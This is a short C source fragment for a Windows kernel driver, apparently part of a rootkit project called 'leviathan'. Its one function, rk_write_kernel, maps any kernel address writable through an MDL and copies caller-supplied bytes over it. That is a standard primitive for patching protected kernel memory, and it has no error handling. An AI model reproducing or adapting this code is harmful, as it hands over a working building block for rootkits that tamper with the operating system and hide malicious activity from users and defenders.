#include "../include/leviathan.h"
NTSTATUS rk_write_kernel(PVOID a,PVOID d,SIZE_T sz){PMDL mdl=IoAllocateMdl(a,(ULONG)sz,FALSE,FALSE,0);MmProbeAndLockPages(mdl,KernelMode,IoModifyAccess);PVOID mp=MmMapLockedPagesSpecifyCache(mdl,KernelMode,MmNonCached,0,FALSE,NormalPagePriority);memcpy(mp,d,sz);MmUnmapLockedPages(mp,mdl);MmUnlockPages(mdl);IoFreeMdl(mdl);return STATUS_SUCCESS;}
